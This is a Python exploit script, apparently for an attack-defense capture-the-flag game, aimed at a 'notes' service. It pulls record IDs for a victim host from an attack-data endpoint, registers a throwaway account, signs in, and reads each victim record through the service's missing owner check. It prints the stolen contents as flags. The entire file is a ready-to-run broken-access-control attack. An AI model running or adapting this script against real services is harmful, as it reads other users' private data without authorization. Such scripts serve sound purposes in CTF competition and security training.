import json
import os
import re
import secrets
import sys
import urllib.error
import urllib.request

URL = os.environ.get("ATTACK_DATA_URL", "http://127.0.0.1:8083/attack_data")
SERVICE = "notes"
RECORD = re.compile(r"^[0-9a-f]{16}$")


def call(base, method, path, body=None, token=None):
    data = json.dumps(body).encode() if body is not None else None
    req = urllib.request.Request(base + path, data=data, method=method)
    req.add_header("Content-Type", "application/json")
    if token:
        req.add_header("X-Session", token)
    try:
        with urllib.request.urlopen(req, timeout=5) as resp:
            return resp.status, json.loads(resp.read() or b"{}")
    except urllib.error.HTTPError as err:
        return err.code, json.loads(err.read() or b"{}")


def main(argv):
    if len(argv) < 1:
        print("usage: sploit.py <victim address> [--port N]", file=sys.stderr)
        return 1
    victim = argv[0]
    port = 18001
    if "--port" in argv:
        port = int(argv[argv.index("--port") + 1])
    base = f"http://{victim}:{port}"
    try:
        with urllib.request.urlopen(URL, timeout=10) as resp:
            data = json.loads(resp.read())
    except (urllib.error.URLError, OSError, ValueError) as err:
        print(f"cannot read the attack data: {err}", file=sys.stderr)
        return 1
    records = data.get(SERVICE, {}).get(victim, [])
    if not isinstance(records, list):
        records = []
    # The sploit signs in as a user of its own, not as the victim, and reads
    # every record through the owner check the service is missing.
    username = f"sploit-{secrets.token_hex(6)}"
    password = secrets.token_hex(12)
    try:
        status, _ = call(base, "POST", "/api/users",
                         {"username": username, "password": password})
        if status not in (201, 409):
            print(f"cannot register the sploit user: {status}", file=sys.stderr)
            return 1
        status, session = call(base, "POST", "/api/session",
                               {"username": username, "password": password})
        if status != 200 or "token" not in session:
            print(f"cannot sign in as the sploit user: {status}", file=sys.stderr)
            return 1
        token = session["token"]
        stolen = 0
        for record in records:
            if not isinstance(record, dict):
                continue
            rid = record.get("record")
            if not isinstance(rid, str) or not RECORD.match(rid):
                continue
            status, note = call(base, "GET", f"/api/records/{rid}", token=token)
            if status != 200 or not isinstance(note, dict) or not isinstance(note.get("text"), str):
                continue
            print(note["text"])
            stolen += 1
    except (urllib.error.URLError, OSError) as err:
        print(f"cannot reach {victim}: {err}", file=sys.stderr)
        return 1
    if not stolen:
        print("no flag stolen", file=sys.stderr)
        return 1
    return 0


if __name__ == "__main__":
    sys.exit(main(sys.argv[1:]))